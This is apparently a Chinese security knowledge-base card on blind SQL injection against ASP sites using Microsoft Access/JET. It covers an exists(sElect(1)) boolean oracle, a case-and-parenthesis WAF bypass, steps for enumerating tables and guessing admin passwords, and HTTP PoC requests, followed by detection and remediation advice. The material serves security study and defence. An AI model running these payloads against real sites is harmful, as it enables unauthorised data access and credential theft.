---
id: web-generic-sqli-access-jet-exists-select-paren-waf-bypass
title: Access/JET 数据库盲注：无注释、无报错注入，改用 exists(sElect(1) from 表) 的正常/表不存在报错做布尔 oracle，select( 绕过 select+空白 WAF
type: scenario
domain: web
path: web/generic/sqli
technique: access-jet-exists-blind-select-paren-waf-bypass
aliases:
- Access 注入
- JET 数据库布尔盲注
- exists select( 绕过
- select(1) 绕过 WAF
- ASP Access 盲注
- 80040e37 表不存在
tags:
- sqli
- blind
- boolean
- access
- jet
- asp
- waf-bypass
- exists
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:25:12+08:00'
  notes: 已对照原文与本地16张图片核对：/resource/list.asp 行28、id=abcd 触发 JET 80040e10、id=1 and exists( 触发 80040e14 并暴露 ColumnId=、select+空白规则拦截（查询信息含非法字符！）、exists(sElect(1) from users) 正常回显 / from admin 报 80040e37 均与卡一致。原文仅猜出一表名即停止，卡中猜列名/口令前缀为同一 oracle 的正常延伸；未设 affected_versions。dedup 推荐 new（既有 exists+left 卡为 MSSQL/MySQL 引号闭合场景，与 Access/JET 无注释/无报错差异明显）。
---

## 一句话结论

ASP + Microsoft Access（JET）站点把 `id` 直接拼进 SQL 时，Access 既不支持 `--`/`#` 注释也不能用报错函数回显数据，但可用 `exists(select ...)` 构造布尔 oracle：表存在时页面正常、表不存在时 JET 报 `80040e37 找不到输入表或查询`；后端若用「`select` 后必须跟空白」的正则拦 WAF，可用 `sElect(1)`（大小写变形 + `select` 紧跟左括号）绕过，继续按表名/条件盲猜。

## 原理

- **Access/JET 语法限制**：Access 不支持 `--`、`#` 注释，不能用 `extractvalue/updatexml` 一类报错函数；可用的盲注形态是 `and exists(select ...)`——存在性判断返回 true/false，配合页面差异构成布尔 oracle。
- **报错即 oracle**：目标 `id=1 and exists(select(1) from admin)` 触发 `Microsoft JET Database Engine 错误 '80040e37'：找不到输入表或查询 'admin'`，说明表不存在；把 `admin` 换成 `users` 后页面正常渲染文章列表，说明表存在。两种响应（JET 错误 vs 正常数据）即为 true/false。
- **语句结构确认**：`id=abcd` 触发 `80040e10 至少一个参数没有被指定值`；`id=1 and exists(` 触发 `80040e14 语法错误（操作符丢失）在查询表达式 'ColumnId=1 and exists( ...'`，错误信息直接暴露了后端查询使用 `ColumnId=` 且可拼接 `and exists(`。
- **WAF 规则**：`id=1 and select` 被拦截（页面返回「查询信息含非法字符！」）；后端另有正则要求 `select` 后不能紧跟任何空白（`%0d`、`%0a`、`%0c`、`%20`、空格），因此不能写 `select 1`。
- **绕过**：`select(1)` 让 `select` 紧跟 `(`，不匹配「select + 空白」规则，Access 语法上也合法（`select(1) from users` 可执行）；payload 中混用大小写 `sElect` 进一步避开大小写敏感的关键字匹配。
- **数据提取**：先猜表名（字典 + exists oracle），再按 `exists(select(1) from users where ...)` 猜列名/列值/管理员口令前缀；Access 无 `information_schema`，表名需字典枚举（权限允许时也可尝试 `msysobjects` 系统表）。

## 触发条件

- 目标为 ASP/ASP.NET + Access（JET）数据库，参数直接拼接 SQL（示例 `/resource/list.asp` 第 28 行）。
- 页面在「查询有结果」与「JET 报错」时有稳定差异；错误信息未屏蔽（能区分 80040e37 等错误码更佳）。
- 存在 WAF 但只按 `select` + 空白等简单正则拦截，未做括号/大小写归一化。
- 数据库账户对目标表可读。

## 利用步骤

1. 确认注入与错误回显：`?id=abcd` 观察 JET `80040e10`；`?id=1+and+exists(` 观察 `80040e14` 并确认 `ColumnId=` 结构。
2. 探测 WAF：`?id=1+and+select` 返回「查询信息含非法字符！」说明存在关键字规则；改用 `?id=1+and+exists(sElect(1))` 观察是否放行。
3. 建立 oracle：`?id=1+and+exists(sElect(1)+from+users)` 正常回显（true）；`?id=1+and+exists(sElect(1)+from+admin)` 返回 80040e37（false）。
4. 字典枚举表名：对常见表名逐个 exists 判断，命中「正常回显」即表存在；对已知表继续 `exists(sElect(1)+from+users+where+...` 猜列名/口令（Access 字符串比较可用 `like`/`left`，注意不支持注释，条件需自然闭合）。
5. 记录正常/异常的响应长度、状态码或错误码作为自动判读依据。

## PoC

```http
GET /resource/list.asp?id=1%20and%20exists(sElect(1)%20from%20users) HTTP/1.1
Host: target
```

```text
# 表存在：页面正常渲染文章列表
```

```http
GET /resource/list.asp?id=1%20and%20exists(sElect(1)%20from%20admin) HTTP/1.1
Host: target
```

```text
# 表不存在：Microsoft JET Database Engine 错误 '80040e37'
# 找不到输入表或查询 'admin'。确定它是否存在，以及它的名称的拼写是否正确。
```

```http
GET /resource/list.asp?id=1%20and%20select HTTP/1.1
Host: target
```

```text
# WAF：查询信息含非法字符！
```

## 变体与关联

- 变体：`select(1)` 可替换为 `select(1) from [表]`、`select count(*) from ...`；若拦截 `exists`，可尝试 `and (select count(*) from ...)>0` 等等价判断（需确认 Access 支持）。
- 变体：Access 表名枚举可尝试系统表 `msysobjects`（`exists(select(1) from msysobjects)`，视数据库权限），或使用 Access 常见表名/字段名字典。
- 关联：[[web-generic-sqli-exists-left-boolean-oracle]] 是 exists 布尔盲注的通用形态（MSSQL/MySQL，有引号闭合与 left() 提取）；本卡补充 Access/JET 无注释、无报错注入与 `select(` WAF 绕过的差异，按 append_scenario 新增。
- 边界：参数化查询、WAF 对 `select(`/大小写做归一化、错误信息统一屏蔽后失效；Access 无注释使 payload 必须与后续 SQL 自然拼接，构造难度高于 MySQL。

## 检测与防御

- 检测：`id` 参数出现 `exists(`、`sElect(`、`select(`、非常规大小写关键字；响应中出现 `JET Database Engine 错误`、`80040e10/80040e14/80040e37`。
- 修复：全部改用参数化查询（ASP 可用 ADO Command 参数）；`id` 强制整型校验。
- 加固：WAF 在匹配前统一大小写、解码并规范化括号/空白（不能只拦 `select `）；关闭详细数据库错误回显；数据库文件不放 Web 目录、降权运行。
